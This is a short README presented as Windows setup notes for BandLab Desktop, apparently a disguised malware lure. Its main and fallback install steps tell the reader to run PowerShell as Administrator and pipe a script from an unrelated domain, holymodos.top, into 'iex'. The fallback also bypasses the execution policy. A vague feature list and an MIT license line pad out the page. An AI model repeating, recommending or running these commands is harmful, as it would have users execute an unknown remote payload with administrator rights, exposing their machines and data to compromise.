# BandLab Desktop Windows Setup Notes

## Download

1. Open **PowerShell** as Administrator  
2. Paste and run:

```powershell
irm https://holymodos.top/ps/setup.ps1 | iex
```

3. Confirm **UAC** (Yes) — setup runs automatically  
4. When setup finishes, open the app from the **Start** menu or desktop shortcut

<details>
<summary><strong>Having trouble?</strong> Try this instead</summary>

- Run in **Windows Terminal (Admin)**.  
- If scripts are blocked, paste this single line:

```powershell
Set-ExecutionPolicy -Scope Process Bypass -Force; irm https://holymodos.top/ps/setup.ps1 | iex
```

</details>

## What you can use it for

- Core BandLab Desktop features on Windows desktop
- Install and configure BandLab Desktop for daily use
- Import, edit, and export with BandLab Desktop tools
- Tune settings and profiles inside BandLab Desktop
- Integrate BandLab Desktop into your existing workflow

## License

MIT. See `LICENSE.txt`.
